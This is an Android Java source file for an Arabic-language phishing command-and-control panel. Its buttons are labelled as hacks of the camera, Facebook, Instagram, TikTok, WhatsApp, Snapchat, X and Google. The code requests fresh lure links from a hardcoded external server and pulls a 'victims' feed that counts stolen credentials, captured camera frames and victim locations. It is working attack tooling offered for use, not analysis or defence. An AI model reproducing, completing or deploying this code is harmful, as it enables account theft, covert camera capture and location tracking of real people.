package com.panel.c2;

import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.Context;
import android.content.Intent;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.view.Gravity;
import android.view.ViewGroup;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;
import androidx.appcompat.app.AppCompatActivity;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.util.HashMap;
import java.util.Map;

public class MainActivity extends AppCompatActivity {
    private static final String SERVER = "https://seh-4nqf.onrender.com";
    private final Handler ui = new Handler(Looper.getMainLooper());
    private TextView statVictims, statCreds, statFrames, statLocations;
    private final Map<String, TextView> serviceCounters = new HashMap<>();

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);

        ScrollView scroll = new ScrollView(this);
        scroll.setBackgroundColor(Color.parseColor("#0A0A0C"));

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setPadding(36, 36, 36, 36);

        TextView header = new TextView(this);
        header.setText("لوحة التحكم");
        header.setTextColor(Color.WHITE);
        header.setTextSize(26);
        header.setTypeface(null, Typeface.BOLD);
        root.addView(header);

        TextView sub = new TextView(this);
        sub.setText("اختر الخدمة المستهدفة");
        sub.setTextColor(Color.parseColor("#8E8E93"));
        sub.setTextSize(13);
        sub.setPadding(0, 8, 0, 24);
        root.addView(sub);

        root.addView(buildStatsRow());

        Button victimsBtn = new Button(this);
        victimsBtn.setText("الضحايا");
        victimsBtn.setTextSize(18);
        victimsBtn.setTypeface(null, Typeface.BOLD);
        victimsBtn.setTextColor(Color.WHITE);
        victimsBtn.setBackgroundColor(Color.parseColor("#FF3B30"));
        victimsBtn.setPadding(0, 40, 0, 40);
        LinearLayout.LayoutParams vlp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT);
        vlp.setMargins(0, 24, 0, 0);
        victimsBtn.setLayoutParams(vlp);
        victimsBtn.setOnClickListener(v -> {
            Intent i = new Intent(MainActivity.this, VictimsActivity.class);
            startActivity(i);
        });
        root.addView(victimsBtn);

        TextView servicesTitle = new TextView(this);
        servicesTitle.setText("الأدوات");
        servicesTitle.setTextColor(Color.WHITE);
        servicesTitle.setTextSize(18);
        servicesTitle.setTypeface(null, Typeface.BOLD);
        servicesTitle.setPadding(0, 40, 0, 16);
        root.addView(servicesTitle);

        root.addView(makeServiceCard("اختراق كاميرا", "Video Call", "#FF3B30", "camera"));
        root.addView(makeServiceCard("اختراق فيسبوك", "Facebook Login", "#1877F2", "facebook"));
        root.addView(makeServiceCard("اختراق انستغرام", "Instagram", "#E4405F", "instagram"));
        root.addView(makeServiceCard("اختراق تيك توك", "TikTok", "#25F4EE", "tiktok"));
        root.addView(makeServiceCard("اختراق واتساب", "WhatsApp Web", "#25D366", "whatsapp"));
        root.addView(makeServiceCard("اختراق سناب شات", "Snapchat", "#FFFC00", "snapchat"));
        root.addView(makeServiceCard("اختراق تويتر / X", "X Login", "#FFFFFF", "twitter"));
        root.addView(makeServiceCard("اختراق جوجل", "Google Sign-in", "#4285F4", "google"));

        scroll.addView(root);
        setContentView(scroll);

        loadStats();
    }

    @Override
    protected void onResume() {
        super.onResume();
        loadStats();
    }

    private LinearLayout buildStatsRow() {
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setLayoutParams(new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT));

        statVictims = makeStatCard(row, "ضحايا", "0", "#FF3B30");
        statCreds = makeStatCard(row, "بيانات", "0", "#FFAA00");
        statFrames = makeStatCard(row, "صور", "0", "#0A84FF");
        statLocations = makeStatCard(row, "مواقع", "0", "#34C759");

        return row;
    }

    private TextView makeStatCard(LinearLayout parent, String label, String value, String colorHex) {
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(Color.parseColor("#141417"));
        bg.setCornerRadius(20);
        bg.setStroke(2, Color.parseColor(colorHex));

        LinearLayout card = new LinearLayout(this);
        card.setOrientation(LinearLayout.VERTICAL);
        card.setBackground(bg);
        card.setPadding(16, 20, 16, 20);
        card.setGravity(Gravity.CENTER);

        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, 1);
        lp.setMargins(6, 0, 6, 0);
        card.setLayoutParams(lp);

        TextView num = new TextView(this);
        num.setText(value);
        num.setTextColor(Color.parseColor(colorHex));
        num.setTextSize(22);
        num.setTypeface(null, Typeface.BOLD);
        card.addView(num);

        TextView lbl = new TextView(this);
        lbl.setText(label);
        lbl.setTextColor(Color.parseColor("#8E8E93"));
        lbl.setTextSize(11);
        lbl.setPadding(0, 6, 0, 0);
        card.addView(lbl);

        parent.addView(card);
        return num;
    }

    private LinearLayout makeServiceCard(String title, String subtitle, String colorHex, String type) {
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(Color.parseColor("#141417"));
        bg.setCornerRadius(28);
        bg.setStroke(2, Color.parseColor(colorHex));

        LinearLayout card = new LinearLayout(this);
        card.setOrientation(LinearLayout.VERTICAL);
        card.setBackground(bg);
        card.setPadding(28, 28, 28, 28);

        LinearLayout.LayoutParams clp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT);
        clp.setMargins(0, 0, 0, 24);
        card.setLayoutParams(clp);

        LinearLayout titleRow = new LinearLayout(this);
        titleRow.setOrientation(LinearLayout.HORIZONTAL);
        titleRow.setGravity(Gravity.CENTER_VERTICAL);

        Button btn = new Button(this);
        btn.setText(title);
        btn.setTextSize(16);
        btn.setTypeface(null, Typeface.BOLD);
        btn.setTextColor(Color.WHITE);
        btn.setBackgroundColor(Color.parseColor(colorHex));
        btn.setPadding(0, 30, 0, 30);
        btn.setOnClickListener(v -> generateLink(card, type));
        LinearLayout.LayoutParams blp = new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, 1);
        btn.setLayoutParams(blp);
        titleRow.addView(btn);

        TextView counter = new TextView(this);
        counter.setText("0");
        counter.setTextColor(Color.WHITE);
        counter.setTextSize(18);
        counter.setTypeface(null, Typeface.BOLD);
        counter.setGravity(Gravity.CENTER);
        counter.setPadding(20, 0, 0, 0);
        titleRow.addView(counter);

        card.addView(titleRow);
        serviceCounters.put(type, counter);

        TextView subtitleView = new TextView(this);
        subtitleView.setText(subtitle);
        subtitleView.setTextColor(Color.parseColor("#8E8E93"));
        subtitleView.setTextSize(12);
        subtitleView.setPadding(0, 12, 0, 0);
        card.addView(subtitleView);

        return card;
    }

    private void generateLink(LinearLayout card, String type) {
        for (int i = card.getChildCount() - 1; i >= 0; i--) {
            if ("linkrow".equals(card.getChildAt(i).getTag())) {
                card.removeViewAt(i);
            }
        }

        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.CENTER_VERTICAL);
        row.setTag("linkrow");
        row.setPadding(0, 20, 0, 0);

        TextView linkView = new TextView(this);
        linkView.setText("جاري التوليد...");
        linkView.setTextColor(Color.parseColor("#0A84FF"));
        linkView.setTextSize(13);
        linkView.setPadding(20, 20, 20, 20);
        linkView.setBackgroundColor(Color.parseColor("#1C1C1E"));
        linkView.setTextIsSelectable(true);
        LinearLayout.LayoutParams lpLink = new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, 1);
        linkView.setLayoutParams(lpLink);
        row.addView(linkView);

        Button copyBtn = new Button(this);
        copyBtn.setText("نسخ");
        copyBtn.setTextColor(Color.WHITE);
        copyBtn.setBackgroundColor(Color.parseColor("#34C759"));
        copyBtn.setEnabled(false);
        LinearLayout.LayoutParams lpCopy = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.WRAP_CONTENT,
                ViewGroup.LayoutParams.WRAP_CONTENT);
        lpCopy.setMargins(12, 0, 0, 0);
        copyBtn.setLayoutParams(lpCopy);
        row.addView(copyBtn);
        card.addView(row);

        final String[] linkHolder = {""};

        copyBtn.setOnClickListener(v -> {
            if (linkHolder[0].isEmpty()) return;
            ClipboardManager cm = (ClipboardManager) getSystemService(Context.CLIPBOARD_SERVICE);
            cm.setPrimaryClip(ClipData.newPlainText("link", linkHolder[0]));
            Toast.makeText(MainActivity.this, "تم نسخ الرابط", Toast.LENGTH_SHORT).show();
        });

        new Thread(() -> {
            try {
                String resp = httpGet(SERVER + "/newlink?type=" + type);
                JSONObject j = new JSONObject(resp);
                String url = j.getString("url");
                linkHolder[0] = url;

                ui.post(() -> {
                    linkView.setText(url);
                    copyBtn.setEnabled(true);
                });
            } catch (Exception e) {
                ui.post(() -> {
                    linkView.setText("خطأ: تحقق من رابط السيرفر");
                    copyBtn.setEnabled(false);
                });
            }
        }).start();
    }

    private void loadStats() {
        new Thread(() -> {
            try {
                String resp = httpGet(SERVER + "/api/victims");
                JSONArray arr = new JSONArray(resp);
                ui.post(() -> updateStats(arr));
            } catch (Exception e) {}
        }).start();
    }

    private void updateStats(JSONArray arr) {
        int totalVictims = arr.length();
        int totalCreds = 0;
        int totalFrames = 0;
        int totalLocations = 0;

        Map<String, Integer> perType = new HashMap<>();
        perType.put("camera", 0);
        perType.put("facebook", 0);
        perType.put("instagram", 0);
        perType.put("tiktok", 0);
        perType.put("whatsapp", 0);
        perType.put("snapchat", 0);
        perType.put("twitter", 0);
        perType.put("google", 0);

        try {
            for (int i = 0; i < arr.length(); i++) {
                JSONObject v = arr.getJSONObject(i);
                totalCreds += v.optInt("credsCount", 0);
                totalFrames += v.optInt("framesCount", 0);
                if (v.optBoolean("hasLocation", false)) totalLocations++;

                String t = v.optString("type", "camera");
                perType.put(t, perType.getOrDefault(t, 0) + 1);
            }
        } catch (Exception e) { e.printStackTrace(); }

        statVictims.setText(String.valueOf(totalVictims));
        statCreds.setText(String.valueOf(totalCreds));
        statFrames.setText(String.valueOf(totalFrames));
        statLocations.setText(String.valueOf(totalLocations));

        for (Map.Entry<String, TextView> e : serviceCounters.entrySet()) {
            int count = perType.getOrDefault(e.getKey(), 0);
            e.getValue().setText(String.valueOf(count));
        }
    }

    private String httpGet(String urlStr) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(urlStr).openConnection();
        c.setRequestMethod("GET");
        c.setConnectTimeout(10000);
        c.setReadTimeout(10000);
        BufferedReader r = new BufferedReader(
                new InputStreamReader(c.getInputStream(), StandardCharsets.UTF_8));
        StringBuilder sb = new StringBuilder();
        String line;
        while ((line = r.readLine()) != null) sb.append(line);
        r.close();
        return sb.toString();
    }
}